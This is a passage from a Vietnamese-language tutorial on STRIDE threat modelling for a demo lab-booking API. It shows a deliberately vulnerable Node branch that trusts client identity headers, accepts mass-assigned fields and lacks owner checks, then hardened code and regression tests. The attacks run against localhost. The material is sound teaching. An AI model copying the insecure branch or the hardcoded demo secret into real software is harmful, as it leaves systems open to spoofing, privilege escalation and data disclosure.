<span class="tok-comment">// Bộ luật STRIDE mini mang tính minh hoạ: kiểm chốt chặn nền trên từng tuyến qua ranh giới</span>
const STRIDE_RULES = [
  { code: 'S', name: 'Spoofing', required: 'signed_session', fix: 'Verify server-signed session/token (never trust client identity headers)' },
  { code: 'T', name: 'Tampering', required: 'input_allowlist', onlyWithBody: true, fix: 'Allowlist body fields &amp; validate bounds on the server' },
  { code: 'R', name: 'Repudiation', required: 'audit_log', onlySensitive: true, fix: 'Write structured audit log (actorId, action, targetId, timestamp)' },
  { code: 'I', name: 'Information Disclosure', required: 'owner_check', onlyPathsMatching: /:id$/, fix: 'Check resource owner or role before returning record' },
  { code: 'D', name: 'Denial of Service', required: 'rate_limit', fix: 'Enforce payload size cap &amp; per-actor rate limit' },
  { code: 'E', name: 'Elevation of Privilege', required: 'server_role_check', onlyPathsMatching: /&#92;/approve$/, fix: 'Enforce lecturer role from verified server session, not client headers' },
];

function auditStride(model) {
  const findings = [];
  for (const ep of model.entryPoints) {
    const [, path] = ep.route.split(' ');
    for (const rule of STRIDE_RULES) {
      if (rule.onlyWithBody &amp;&amp; !ep.acceptsBody) continue;
      if (rule.onlySensitive &amp;&amp; !ep.sensitiveAction) continue;
      if (rule.onlyPathsMatching &amp;&amp; !rule.onlyPathsMatching.test(path)) continue;
      if (!ep.controls.includes(rule.required)) {
        findings.push({
          route: ep.route,
          stride: &#96;[&#36;{rule.code}] &#36;{rule.name}&#96;,
          missingControl: rule.required,
          mitigation: rule.fix,
        });
      }
    }
  }
  return findings;
}

console.log(&#96;=== THREAT MODEL: &#36;{labFlowModel.appName} ===&#96;);
console.log(&#96;Trust boundary: &#36;{labFlowModel.trustBoundary}&#96;);
console.log('Assets:');
for (const a of labFlowModel.assets) {
  console.log(&#96;  - [&#36;{a.sensitivity}] &#36;{a.id}: &#36;{a.name}&#96;);
}

const beforeFindings = auditStride(labFlowModel);
console.log(&#96;&#92;n[BEFORE HARDENING] Unmitigated STRIDE threats found: &#36;{beforeFindings.length}&#96;);
for (const f of beforeFindings) {
  console.log(&#96;  ! &#36;{f.stride} on &#36;{f.route}&#96;);
  console.log(&#96;    Missing: &#36;{f.missingControl} -&gt; Fix: &#36;{f.mitigation}&#96;);
}

<span class="tok-comment">// Áp đủ các chốt chặn tìm ra từ buổi mô hình hoá mối đe doạ 20 phút</span>
labFlowModel.entryPoints[0].controls.push('input_allowlist', 'rate_limit', 'audit_log');
labFlowModel.entryPoints[1].controls.push('owner_check', 'rate_limit');
labFlowModel.entryPoints[2].controls.push('signed_session', 'server_role_check', 'audit_log', 'rate_limit');

const afterFindings = auditStride(labFlowModel);
console.log(&#96;&#92;n[AFTER HARDENING] Unmitigated STRIDE threats found: &#36;{afterFindings.length}&#96;);</code></pre>
<div class="out">=== THREAT MODEL: LabFlow (University Lab Booking API) ===
Trust boundary: Internet (Browser / Mobile Client) -&gt; API Server
Assets:
  - [CRITICAL] session_secret: Session signing secret
  - [HIGH] booking_records: Lab booking records &amp; notes
  - [HIGH] approval_state: Booking approval integrity
  - [MEDIUM] api_availability: API uptime &amp; rate budget

[BEFORE HARDENING] Unmitigated STRIDE threats found: 9
  ! [T] Tampering on POST /api/bookings
    Missing: input_allowlist -&gt; Fix: Allowlist body fields &amp; validate bounds on the server
  ! [R] Repudiation on POST /api/bookings
    Missing: audit_log -&gt; Fix: Write structured audit log (actorId, action, targetId, timestamp)
  ! [D] Denial of Service on POST /api/bookings
    Missing: rate_limit -&gt; Fix: Enforce payload size cap &amp; per-actor rate limit
  ! [I] Information Disclosure on GET /api/bookings/:id
    Missing: owner_check -&gt; Fix: Check resource owner or role before returning record
  ! [D] Denial of Service on GET /api/bookings/:id
    Missing: rate_limit -&gt; Fix: Enforce payload size cap &amp; per-actor rate limit
  ! [S] Spoofing on POST /api/bookings/:id/approve
    Missing: signed_session -&gt; Fix: Verify server-signed session/token (never trust client identity headers)
  ! [R] Repudiation on POST /api/bookings/:id/approve
    Missing: audit_log -&gt; Fix: Write structured audit log (actorId, action, targetId, timestamp)
  ! [D] Denial of Service on POST /api/bookings/:id/approve
    Missing: rate_limit -&gt; Fix: Enforce payload size cap &amp; per-actor rate limit
  ! [E] Elevation of Privilege on POST /api/bookings/:id/approve
    Missing: server_role_check -&gt; Fix: Enforce lecturer role from verified server session, not client headers

[AFTER HARDENING] Unmitigated STRIDE threats found: 0</div>
<p>Hãy nhìn kết quả thật vừa in ra: chưa cần viết một câu truy vấn CSDL nào, bộ kiểm STRIDE 20 phút đã ghi nhận <strong>9 phát hiện thiếu chốt chặn nền</strong> chỉ trên ba route — và trao cho bạn danh sách rõ ràng để cài đặt và kiểm thử. Lưu ý rằng đây là bộ luật mini mang tính minh hoạ: <strong>"9 phát hiện" không đồng nghĩa với "9 lỗ hổng thật"</strong> — chúng là các lời nhắc tự động để kỹ sư rà lại ngữ cảnh từng route (ví dụ luật <code>T</code> chỉ chạy khi <code>acceptsBody: true</code>, tránh báo nhầm yêu cầu lọc body lên tuyến không nhận body như <code>POST /api/bookings/:id/approve</code>).</p>

<h4>Bước 2 — Tự tay phá cả 6 mối đe doạ STRIDE trên bản có lỗ, rồi xem bản đã vá chặn sạch</h4>
<p>Bây giờ hãy nhìn cả sáu mối đe doạ xảy ra tận mắt bằng code thật. Lưu tệp sau thành <code>02-pha-va-va-tu-stride.mjs</code> và chạy <code>node 02-pha-va-va-tu-stride.mjs</code>. Chương trình dựng API LabFlow mini bằng chuẩn <code>Request</code>/<code>Response</code> và chạy đúng 6 tình huống S–T–R–I–D–E trước lên bản có lỗ (<code>hardened=false</code>), sau đó chạy lại lên bản đã vá (<code>hardened=true</code>):</p>
<pre><code class="language-javascript"><span class="tok-comment">// Demo 2: Phá thử và vá đủ cả 6 nhóm mối đe doạ STRIDE trên API LabFlow cục bộ.</span>
<span class="tok-comment">// Chạy 100% trên máy bằng Node 22+ với Web Standard Request/Response + node:crypto.</span>

import { createHmac, timingSafeEqual } from 'node:crypto';
import { pathToFileURL } from 'node:url';

<span class="tok-comment">// Chỉ để demo: khi chạy thật phải đọc bí mật từ process.env (Ch 7), thêm hạn dùng (exp)</span>
<span class="tok-comment">// và đối chiếu phiên/roleVersion trong CSDL/Redis (Ch 4) — vai trò nhúng trong token sẽ bị cũ khi đổi quyền.</span>
const SESSION_SECRET = 'demo_labflow_local_secret_key_2026';

export function signToken(userId, role) {
  const payload = &#96;&#36;{userId}:&#36;{role}&#96;;
  const sig = createHmac('sha256', SESSION_SECRET).update(payload).digest('hex');
  return &#96;&#36;{payload}:&#36;{sig}&#96;;
}

export function verifyToken(token) {
  if (typeof token !== 'string') return null;
  const parts = token.split(':');
  if (parts.length !== 3) return null;
  const [userId, role, providedSig] = parts;
  const expectedSig = createHmac('sha256', SESSION_SECRET)
    .update(&#96;&#36;{userId}:&#36;{role}&#96;)
    .digest('hex');
  const a = Buffer.from(providedSig, 'utf8');
  const b = Buffer.from(expectedSig, 'utf8');
  if (a.length !== b.length || !timingSafeEqual(a, b)) return null;
  return { userId, role };
}

<span class="tok-comment">// Lưu ý: cờ 'hardened' chỉ là công tắc minh hoạ để 1 tệp chạy được cả TRƯỚC và SAU khi vá.</span>
<span class="tok-comment">// Trong code thật, bỏ hẳn cờ này và luôn chỉ giữ nhánh đã vá.</span>
export function createLabFlowApp({ hardened = false, maxRequests = 3, maxBodyBytes = 1024 } = {}) {
  const bookings = new Map([
    ['101', { id: '101', ownerId: 'an', room: 'Lab-A1', hours: 2, status: 'pending', note: 'SWP391 demo' }],
    ['102', { id: '102', ownerId: 'binh', room: 'Lab-B2', hours: 3, status: 'approved', note: 'Private thesis data' }],
  ]);
  const auditLogs = [];
  const rateCounts = new Map();

  async function handle(request) {
    const url = new URL(request.url);

    <span class="tok-comment">// [D] Từ chối dịch vụ (phần 1): chặn body quá cỡ trước khi phân tích</span>
    const rawBody = request.method === 'POST' ? await request.text() : '';
    if (hardened &amp;&amp; Buffer.byteLength(rawBody, 'utf8') &gt; maxBodyBytes) {
      return Response.json({ error: 'PAYLOAD_TOO_LARGE' }, { status: 413 });
    }

    <span class="tok-comment">// [S] Giả mạo danh tính: kiểm token ký HMAC thay vì tin header từ client</span>
    let actor;
    if (hardened) {
      const auth = request.headers.get('authorization') || '';
      const token = auth.startsWith('Bearer ') ? auth.slice(7) : '';
      actor = verifyToken(token);
      if (!actor) return Response.json({ error: 'INVALID_TOKEN' }, { status: 401 });
    } else {
      <span class="tok-comment">// Bản có lỗ: tin mù quáng header do phía gọi tự gắn</span>
      actor = {
        userId: request.headers.get('x-user-id') || 'guest',
        role: request.headers.get('x-user-role') || 'student',
      };
    }

    <span class="tok-comment">// [D] Từ chối dịch vụ (phần 2): rate limit theo actor.userId đã xác thực (TUYỆT ĐỐI không tin header IP client!)</span>
    if (hardened) {
      const rateKey = actor.userId;
      const count = (rateCounts.get(rateKey) || 0) + 1;
      rateCounts.set(rateKey, count);
      if (count &gt; maxRequests) {
        return Response.json({ error: 'RATE_LIMITED' }, { status: 429 });
      }
    }

    <span class="tok-comment">// Tuyến 1: GET /api/bookings/:id  ([I] Lộ thông tin / IDOR)</span>
    const getMatch = url.pathname.match(/^&#92;/api&#92;/bookings&#92;/(&#92;d+)$/);
    if (request.method === 'GET' &amp;&amp; getMatch) {
      const booking = bookings.get(getMatch[1]);
      if (!booking) return Response.json({ error: 'NOT_FOUND' }, { status: 404 });
      if (hardened &amp;&amp; booking.ownerId !== actor.userId &amp;&amp; actor.role !== 'lecturer') {
        return Response.json({ error: 'FORBIDDEN' }, { status: 403 });
      }
      return Response.json({ booking }, { status: 200 });
    }

    <span class="tok-comment">// Tuyến 2: POST /api/bookings  ([T] Can thiệp dữ liệu / Mass Assignment)</span>
    if (request.method === 'POST' &amp;&amp; url.pathname === '/api/bookings') {
      const body = rawBody ? JSON.parse(rawBody) : {};
      if (!hardened) {
        <span class="tok-comment">// Bản có lỗ: chép thẳng mọi trường client gửi lên vào bản ghi</span>
        const record = { id: '103', ownerId: actor.userId, status: 'pending', ...body };
        bookings.set(record.id, record);
        return Response.json({ booking: record }, { status: 201 });
      }
      <span class="tok-comment">// Bản đã vá: lọc danh sách trắng trường + kiểm miền giá trị + server tự gán ownerId/status</span>
      if (typeof body.room !== 'string' || !/^Lab-[A-Z]&#92;d$/.test(body.room)) {
        return Response.json({ error: 'INVALID_ROOM' }, { status: 400 });
      }
      if (!Number.isInteger(body.hours) || body.hours &lt; 1 || body.hours &gt; 4) {
        return Response.json({ error: 'INVALID_HOURS' }, { status: 400 });
      }
      const record = {
        id: '103',
        ownerId: actor.userId,
        room: body.room,
        hours: body.hours,
        status: 'pending',
      };
      bookings.set(record.id, record);
      auditLogs.push({ actorId: actor.userId, action: 'BOOKING_CREATE', targetId: record.id });
      return Response.json({ booking: record }, { status: 201 });
    }

    <span class="tok-comment">// Tuyến 3: POST /api/bookings/:id/approve  ([E] Leo thang đặc quyền + [R] Chối bỏ)</span>
    const approveMatch = url.pathname.match(/^&#92;/api&#92;/bookings&#92;/(&#92;d+)&#92;/approve$/);
    if (request.method === 'POST' &amp;&amp; approveMatch) {
      const booking = bookings.get(approveMatch[1]);
      if (!booking) return Response.json({ error: 'NOT_FOUND' }, { status: 404 });
      if (actor.role !== 'lecturer') {
        return Response.json({ error: 'LECTURER_ROLE_REQUIRED' }, { status: 403 });
      }
      booking.status = 'approved';
      if (hardened) {
        <span class="tok-comment">// [R] Chống chối bỏ: ghi log kiểm toán có cấu trúc (không ghi token/mật khẩu)</span>
        auditLogs.push({ actorId: actor.userId, action: 'BOOKING_APPROVE', targetId: booking.id });
      }
      return Response.json({ booking, auditLogCount: auditLogs.length }, { status: 200 });
    }

    return Response.json({ error: 'ROUTE_NOT_FOUND' }, { status: 404 });
  }

  return { handle, auditLogs };
}

async function runRound(label, hardened) {
  console.log(&#96;&#92;n=== &#36;{label} (hardened=&#36;{hardened}) ===&#96;);
  const studentToken = signToken('an', 'student');
  const lecturerToken = signToken('dr_minh', 'lecturer');

  <span class="tok-comment">// [S] Giả mạo: gửi header giả danh giảng viên + token chữ ký giả</span>
  const appS = createLabFlowApp({ hardened });
  const resS = await appS.handle(new Request('http://127.0.0.1/api/bookings/101', {
    headers: { 'x-user-id': 'dr_minh', authorization: 'Bearer an:student:0000forged' },
  }));
  console.log(&#96;[S] Spoofing       -&gt; HTTP &#36;{resS.status}&#96;, JSON.stringify(await resS.json()));

  <span class="tok-comment">// [T] Can thiệp: nhét giờ âm + tự duyệt status=approved + đổi chủ trong JSON</span>
  const appT = createLabFlowApp({ hardened });
  const resT = await appT.handle(new Request('http://127.0.0.1/api/bookings', {
    method: 'POST',
    headers: { 'x-user-id': 'an', authorization: &#96;Bearer &#36;{studentToken}&#96; },
    body: JSON.stringify({ room: 'Lab-A1', hours: -5, status: 'approved', ownerId: 'dr_minh' }),
  }));
  console.log(&#96;[T] Tampering      -&gt; HTTP &#36;{resT.status}&#96;, JSON.stringify(await resT.json()));

  <span class="tok-comment">// [R] Chối bỏ: giảng viên thật duyệt đơn 101 -&gt; có lưu dấu vết kiểm toán không?</span>
  const appR = createLabFlowApp({ hardened });
  const resR = await appR.handle(new Request('http://127.0.0.1/api/bookings/101/approve', {
    method: 'POST',
    headers: { 'x-user-id': 'dr_minh', 'x-user-role': 'lecturer', authorization: &#96;Bearer &#36;{lecturerToken}&#96; },
  }));
  const dataR = await resR.json();
  console.log(&#96;[R] Repudiation    -&gt; HTTP &#36;{resR.status} auditLogCount=&#36;{dataR.auditLogCount} entry=&#36;{JSON.stringify(appR.auditLogs[0] || null)}&#96;);

  <span class="tok-comment">// [I] Lộ thông tin: sinh viên 'an' đọc trộm đơn 102 của 'binh'</span>
  const appI = createLabFlowApp({ hardened });
  const resI = await appI.handle(new Request('http://127.0.0.1/api/bookings/102', {
    headers: { 'x-user-id': 'an', authorization: &#96;Bearer &#36;{studentToken}&#96; },
  }));
  console.log(&#96;[I] InfoDisclosure -&gt; HTTP &#36;{resI.status}&#96;, JSON.stringify(await resI.json()));

  <span class="tok-comment">// [D] Từ chối dịch vụ: gửi body quá cỡ (vượt 1 KB) + bắn dồn 4 request vượt ngưỡng 3 (dù đổi x-client-ip liên tục)</span>
  const appD = createLabFlowApp({ hardened, maxRequests: 3, maxBodyBytes: 1024 });
  const resBig = await appD.handle(new Request('http://127.0.0.1/api/bookings', {
    method: 'POST',
    headers: { 'x-user-id': 'an', authorization: &#96;Bearer &#36;{studentToken}&#96; },
    body: JSON.stringify({ room: 'Lab-A1', hours: 1, pad: 'x'.repeat(1500) }),
  }));
  const statuses = [];
  for (let i = 0; i &lt; 4; i++) {
    const r = await appD.handle(new Request('http://127.0.0.1/api/bookings/101', {
      headers: {
        'x-user-id': 'an',
        'x-client-ip': &#96;203.0.113.&#36;{i + 1}&#96;, <span class="tok-comment">// Đổi header giả vẫn KHÔNG được phép né 429</span>
        authorization: &#96;Bearer &#36;{studentToken}&#96;,
      },
    }));
    statuses.push(r.status);
  }
  console.log(&#96;[D] DoS            -&gt; bigBody=HTTP &#36;{resBig.status}, burst4=&#36;{JSON.stringify(statuses)}&#96;);

  <span class="tok-comment">// [E] Leo thang đặc quyền: sinh viên gắn header x-user-role: lecturer để tự duyệt đơn</span>
  const appE = createLabFlowApp({ hardened });
  const resE = await appE.handle(new Request('http://127.0.0.1/api/bookings/101/approve', {
    method: 'POST',
    headers: { 'x-user-id': 'an', 'x-user-role': 'lecturer', authorization: &#96;Bearer &#36;{studentToken}&#96; },
  }));
  console.log(&#96;[E] ElevPrivilege  -&gt; HTTP &#36;{resE.status}&#96;, JSON.stringify(await resE.json()));
}

if (process.argv[1] &amp;&amp; import.meta.url === pathToFileURL(process.argv[1]).href) {
  await runRound('BEFORE FIX (vulnerable)', false);
  await runRound('AFTER FIX (hardened by STRIDE)', true);
}</code></pre>
<div class="out">=== BEFORE FIX (vulnerable) (hardened=false) ===
[S] Spoofing       -&gt; HTTP 200 {"booking":{"id":"101","ownerId":"an","room":"Lab-A1","hours":2,"status":"pending","note":"SWP391 demo"}}
[T] Tampering      -&gt; HTTP 201 {"booking":{"id":"103","ownerId":"dr_minh","status":"approved","room":"Lab-A1","hours":-5}}
[R] Repudiation    -&gt; HTTP 200 auditLogCount=0 entry=null
[I] InfoDisclosure -&gt; HTTP 200 {"booking":{"id":"102","ownerId":"binh","room":"Lab-B2","hours":3,"status":"approved","note":"Private thesis data"}}
[D] DoS            -&gt; bigBody=HTTP 201, burst4=[200,200,200,200]
[E] ElevPrivilege  -&gt; HTTP 200 {"booking":{"id":"101","ownerId":"an","room":"Lab-A1","hours":2,"status":"approved","note":"SWP391 demo"},"auditLogCount":0}

=== AFTER FIX (hardened by STRIDE) (hardened=true) ===
[S] Spoofing       -&gt; HTTP 401 {"error":"INVALID_TOKEN"}
[T] Tampering      -&gt; HTTP 400 {"error":"INVALID_HOURS"}
[R] Repudiation    -&gt; HTTP 200 auditLogCount=1 entry={"actorId":"dr_minh","action":"BOOKING_APPROVE","targetId":"101"}
[I] InfoDisclosure -&gt; HTTP 403 {"error":"FORBIDDEN"}
[D] DoS            -&gt; bigBody=HTTP 413, burst4=[200,200,200,429]
[E] ElevPrivilege  -&gt; HTTP 403 {"error":"LECTURER_ROLE_REQUIRED"}</div>
<p><em>Giải thích nhanh cú pháp &amp; lưu ý thực tế:</em> (1) Cờ <code>hardened</code> chỉ là công tắc minh hoạ để một tệp chạy được hai trạng thái trước/sau; trong dự án thật bạn bỏ hẳn cờ này và chỉ giữ nhánh an toàn. (2) Việc viết thẳng <code>SESSION_SECRET</code> trong mã và dùng token rút gọn <code>userId:role:sig</code> không có hạn dùng hay thu hồi <strong>chỉ phục vụ demo cục bộ này</strong> — khi chạy thật, bạn phải đọc bí mật từ <code>process.env</code> (Chương 7), thêm trường hạn dùng <code>exp</code> và đối chiếu phiên/<code>roleVersion</code> trong CSDL hoặc Redis (Chương 4), bởi vì vai trò (role) nhúng thẳng trong token sẽ lập tức bị cũ ngay khi quyền của người dùng bị thay đổi. (3) Hãy chú ý thứ tự đặt rate limit: ta xác thực token trước rồi mới đếm theo <code>actor.userId</code> đã kiểm chứng, <strong>tuyệt đối không khoá rate limit theo header do client tự khai</strong> như <code>x-client-ip</code> hay <code>X-Forwarded-For</code> chưa lọc (kẻ gọi chỉ cần đổi header này ở mỗi request là né gọn <code>429</code>); với các tuyến chưa đăng nhập như <code>/login</code>, hãy khoá theo IP kết nối TCP thật hoặc header do reverse proxy tin cậy ghi đè ở Ranh giới 1. (4) <code>createHmac('sha256', SESSION_SECRET)</code> cùng <code>timingSafeEqual(a, b)</code> kiểm tra chữ ký trong thời gian cố định (luôn kiểm độ dài byte bằng nhau trước), còn đoạn kiểm <code>import.meta.url</code> ở cuối giúp tệp không in thừa khi Bước 3 nạp (<code>import</code>) để chạy test.</p>

<h4>Bước 3 — Khoá chặt cả 6 chốt chặn STRIDE bằng bộ test hồi quy tự động</h4>
<p>Câu hỏi 4 của Adam Shostack là: <em>"Chúng ta đã làm đủ tốt chưa?"</em> Câu trả lời vững nhất trong kỹ thuật phần mềm là một bộ test chạy xanh sẽ báo đỏ ngay lập tức nếu sau này ai đó vô tình xoá mất một chốt chặn bảo mật. Lưu tệp sau cạnh Demo 2 với tên <code>03-kiem-thu-stride.mjs</code> rồi chạy <code>node --test --test-reporter=spec 03-kiem-thu-stride.mjs</code>:</p>
<pre><code class="language-javascript"><span class="tok-comment">// Demo 3: Bộ test hồi quy bảo mật ánh xạ 1-đối-1 với đủ 6 dòng bảng STRIDE.</span>
<span class="tok-comment">// Chạy bằng: node --test --test-reporter=spec chay/sec-0-2-mo-hinh-de-doa/03-kiem-thu-stride.mjs</span>

import test from 'node:test';
import assert from 'node:assert/strict';
import { createLabFlowApp, signToken } from './02-pha-va-va-tu-stride.mjs';

const studentToken = signToken('an', 'student');
const lecturerToken = signToken('dr_minh', 'lecturer');

test('[S] Spoofing: rejects forged token even when x-user-id header is present', async () =&gt; {
  const { handle } = createLabFlowApp({ hardened: true });
  const res = await handle(new Request('http://127.0.0.1/api/bookings/101', {
    headers: { 'x-user-id': 'dr_minh', authorization: 'Bearer dr_minh:lecturer:bad_sig' },
  }));
  assert.equal(res.status, 401);
});

test('[T] Tampering: rejects out-of-range hours and ignores client-supplied status/ownerId', async () =&gt; {
  const { handle } = createLabFlowApp({ hardened: true });
  const bad = await handle(new Request('http://127.0.0.1/api/bookings', {
    method: 'POST',
    headers: { authorization: &#96;Bearer &#36;{studentToken}&#96; },
    body: JSON.stringify({ room: 'Lab-A1', hours: -3 }),
  }));
  assert.equal(bad.status, 400);

  const tampered = await handle(new Request('http://127.0.0.1/api/bookings', {
    method: 'POST',
    headers: { authorization: &#96;Bearer &#36;{studentToken}&#96; },
    body: JSON.stringify({ room: 'Lab-A1', hours: 2, status: 'approved', ownerId: 'dr_minh' }),
  }));
  assert.equal(tampered.status, 201);
  const { booking } = await tampered.json();
  assert.equal(booking.status, 'pending');
  assert.equal(booking.ownerId, 'an');
});

test('[R] Repudiation: records structured audit log when a lecturer approves a booking', async () =&gt; {
  const { handle, auditLogs } = createLabFlowApp({ hardened: true });
  const res = await handle(new Request('http://127.0.0.1/api/bookings/101/approve', {
    method: 'POST',
    headers: { authorization: &#96;Bearer &#36;{lecturerToken}&#96; },
  }));
  assert.equal(res.status, 200);
  assert.equal(auditLogs.length, 1);
  assert.deepEqual(auditLogs[0], { actorId: 'dr_minh', action: 'BOOKING_APPROVE', targetId: '101' });
});

test('[I] Information Disclosure: blocks student from reading another student booking', async () =&gt; {
  const { handle } = createLabFlowApp({ hardened: true });
  const res = await handle(new Request('http://127.0.0.1/api/bookings/102', {
    headers: { authorization: &#96;Bearer &#36;{studentToken}&#96; },
  }));
  assert.equal(res.status, 403);
});

test('[D] Denial of Service: rejects oversized body with 413 and burst traffic with 429 even when x-client-ip rotates', async () =&gt; {
  const { handle } = createLabFlowApp({ hardened: true, maxRequests: 2, maxBodyBytes: 512 });
  const big = await handle(new Request('http://127.0.0.1/api/bookings', {
    method: 'POST',
    headers: { authorization: &#96;Bearer &#36;{studentToken}&#96; },
    body: JSON.stringify({ room: 'Lab-A1', hours: 1, pad: 'x'.repeat(800) }),
  }));
  assert.equal(big.status, 413);

  const r1 = await handle(new Request('http://127.0.0.1/api/bookings/101', { headers: { 'x-client-ip': '203.0.113.1', authorization: &#96;Bearer &#36;{studentToken}&#96; } }));
  const r2 = await handle(new Request('http://127.0.0.1/api/bookings/101', { headers: { 'x-client-ip': '203.0.113.2', authorization: &#96;Bearer &#36;{studentToken}&#96; } }));
  const r3 = await handle(new Request('http://127.0.0.1/api/bookings/101', { headers: { 'x-client-ip': '203.0.113.3', authorization: &#96;Bearer &#36;{studentToken}&#96; } }));
  assert.deepEqual([r1.status, r2.status, r3.status], [200, 200, 429]);
});

test('[E] Elevation of Privilege: blocks student from approving booking even with spoofed header', async () =&gt; {
  const { handle } = createLabFlowApp({ hardened: true });
  const res = await handle(new Request('http://127.0.0.1/api/bookings/101/approve', {
    method: 'POST',
    headers: { 'x-user-role': 'lecturer', authorization: &#96;Bearer &#36;{studentToken}&#96; },
  }));
  assert.equal(res.status, 403);
});</code></pre>
<div class="out">✔ [S] Spoofing: rejects forged token even when x-user-id header is present (11.529125ms)
✔ [T] Tampering: rejects out-of-range hours and ignores client-supplied status/ownerId (0.987584ms)
✔ [R] Repudiation: records structured audit log when a lecturer approves a booking (0.56875ms)
✔ [I] Information Disclosure: blocks student from reading another student booking (0.2195ms)
✔ [D] Denial of Service: rejects oversized body with 413 and burst traffic with 429 even when x-client-ip rotates (0.614125ms)
✔ [E] Elevation of Privilege: blocks student from approving booking even with spoofed header (0.222ms)
ℹ tests 6
ℹ suites 0
ℹ pass 6
ℹ fail 0
ℹ cancelled 0
ℹ skipped 0
ℹ todo 0
ℹ duration_ms 76.790417</div>

<h4>Cách kỹ sư phát hiện lỗ hổng thiết kế &amp; các công cụ thật ngoài ngành</h4>
<ul>
  <li><strong>Kiểm kê bề mặt tấn công thủ công (5 phút trên mọi repo):</strong> liệt kê mọi tệp khai báo route (ví dụ tìm <code>router.(get|post|put|patch|delete)</code> trong Express hoặc <code>@(Get|Post|Put|Patch|Delete)Mapping</code> trong Spring Boot) và kiểm từng tuyến có đủ 4 cột: xác thực, kiểm chủ/vai trò, kiểm hợp lệ đầu vào và giới hạn tần suất chưa.</li>
  <li><strong>OWASP Threat Dragon:</strong> ứng dụng mã nguồn mở miễn phí (bản desktop và web) giúp vẽ DFD, kẻ ranh giới tin cậy và gắn trực tiếp mối đe doạ STRIDE + biện pháp giảm thiểu (lưu thành tệp JSON trong Git ngay cạnh mã nguồn).</li>
  <li><strong>Microsoft Threat Modeling Tool:</strong> công cụ phổ biến trên Windows tự động gợi ý các mối đe doạ STRIDE ngay khi bạn vẽ DFD và đường ranh giới tin cậy.</li>
  <li><strong>Threagile &amp; OWASP pytm (Threat Modeling as Code):</strong> công cụ mã nguồn mở bằng YAML/Python hoạt động theo đúng nguyên lý của Demo 1 — mô tả tài sản, ranh giới và luồng dữ liệu bằng code để CI tự động cảnh báo khi thiếu chốt chặn.</li>
  <li><strong>OWASP Cornucopia:</strong> bộ bài (bản giấy và bản web) các nhóm hay dùng lúc lập kế hoạch sprint để buổi tìm lỗi STRIDE trong 20 phút trở nên trực quan và đỡ bỏ sót.</li>
</ul>

<h4>Bên Spring Boot / Java</h4>
<p>Nếu bạn cũng viết backend bằng Java / Spring Boot (ở các môn học trên trường hoặc trong đội dự án doanh nghiệp khi đi OJT), đoạn mã dưới đây <strong>minh hoạ 4 trong 6 chốt chặn STRIDE là S, T, R và E</strong> bằng annotation của Spring Security, tách DTO riêng (Data Transfer Object — đối tượng nhận dữ liệu tách khỏi <code>@Entity</code> CSDL để chặn Tampering/Mass Assignment), Bean Validation và audit log. Lưu ý rằng <strong>[I] Lộ thông tin</strong> (kiểm chủ sở hữu trên tuyến <code>GET /api/bookings/{id}</code> ở tầng controller/service) và <strong>[D] Từ chối dịch vụ</strong> (giới hạn kích thước body và rate limit ở Nginx, Spring Cloud Gateway hoặc Bucket4j) nằm ngoài đoạn controller ngắn này, và mã chỉ minh hoạ cú pháp (không chạy trong bài):</p>
<pre><code class="language-java"><span class="tok-comment">// Minh hoạ controller Spring Boot áp dụng chốt chặn S, T, R và E (không chạy trong bài; I và D được chặn ngoài đoạn này).</span>
<span class="tok-comment">// QUAN TRỌNG: phải bật @EnableMethodSecurity trên lớp @Configuration của Spring Security thì @PreAuthorize mới có hiệu lực.</span>
import jakarta.validation.Valid;
import jakarta.validation.constraints.*;
import org.slf4j.Logger;
import org.slf4j.LoggerFactory;
import org.springframework.security.access.prepost.PreAuthorize;
import org.springframework.security.core.annotation.AuthenticationPrincipal;
import org.springframework.security.core.userdetails.UserDetails;
import org.springframework.web.bind.annotation.*;

<span class="tok-comment">// [T] Chống Can thiệp / Mass Assignment: record DTO CHỈ nhận room &amp; hours (không nhận status/ownerId)</span>
public record CreateBookingRequest(
    @NotBlank @Pattern(regexp = "^Lab-[A-Z]&#92;&#92;d$") String room,
    @Min(1) @Max(4) int hours
) {}

@RestController
@RequestMapping("/api/bookings")
public class BookingController {
    private static final Logger auditLog = LoggerFactory.getLogger("SECURITY_AUDIT");

    @PostMapping
    public BookingDto create(
            @Valid @RequestBody CreateBookingRequest body,
            @AuthenticationPrincipal UserDetails user) { <span class="tok-comment">// [S] Danh tính đã được Spring Security xác thực</span>
        <span class="tok-comment">// Chủ sở hữu lấy từ phiên thật; trạng thái luôn được tầng service ép là "pending"</span>
        return bookingService.createPending(user.getUsername(), body.room(), body.hours());
    }

    @PostMapping("/{id}/approve")
    @PreAuthorize("hasRole('LECTURER')") <span class="tok-comment">// [E] Kiểm vai trò ở server (cần @EnableMethodSecurity)</span>
    public BookingDto approve(
            @PathVariable Long id,
            @AuthenticationPrincipal UserDetails lecturer) {
        BookingDto updated = bookingService.approve(id);
        <span class="tok-comment">// [R] Chống chối bỏ: ghi audit log có cấu trúc (không ghi token hay mật khẩu)</span>
        auditLog.info("action=BOOKING_APPROVE actor={} targetId={}", lecturer.getUsername(), id);
        return updated;
    }
}</code></pre>
<p><em>Giải thích nhanh cú pháp Java &amp; lưu ý Spring:</em> từ khoá <code>record</code> (có từ Java 16) khai báo một lớp chứa dữ liệu bất biến chỉ trong ba dòng — dùng <code>CreateBookingRequest</code> thay vì gắn thẳng entity CSDL chặn đứng việc kẻ gọi nhét <code>status</code> hay <code>ownerId</code> vào JSON. Annotation <code>@Valid</code> tự động chạy luật <code>@Pattern</code> và <code>@Min/@Max</code> trước khi vào thân hàm, còn <code>@AuthenticationPrincipal</code> bơm thông tin người dùng đã xác thực từ Spring Security. <strong>Lưu ý dễ dính bẫy:</strong> <code>@PreAuthorize("hasRole('LECTURER')")</code> sẽ bị bỏ qua hoàn toàn nếu bạn quên bật <code>@EnableMethodSecurity</code> trên lớp <code>@Configuration</code> bảo mật của Spring. Cuối cùng, nhớ kết hợp controller này với kiểm chủ sở hữu ở tuyến <code>GET /{id}</code> (<strong>[I]</strong>) và giới hạn body/rate limit ở lớp proxy hoặc filter (<strong>[D]</strong>).</p>

<h3>Ở công ty làm thế nào</h3>
<p>Ở các đội kỹ thuật chuyên nghiệp, mô hình hoá mối đe doạ <strong>không phải</strong> cuộc họp hành chính kéo dài hai tuần — nó được lồng gọn vào quy trình hằng ngày:</p>
<ol>
  <li><strong>Một khung "Security &amp; Threats" dài 10 dòng trong mỗi tài liệu thiết kế (Design Doc / RFC):</strong> trước khi code tính năng mới, tác giả liệt kê tài sản bị chạm tới, ranh giới tin cậy mới sinh ra và 3–5 gạch đầu dòng STRIDE kèm cách chặn.</li>
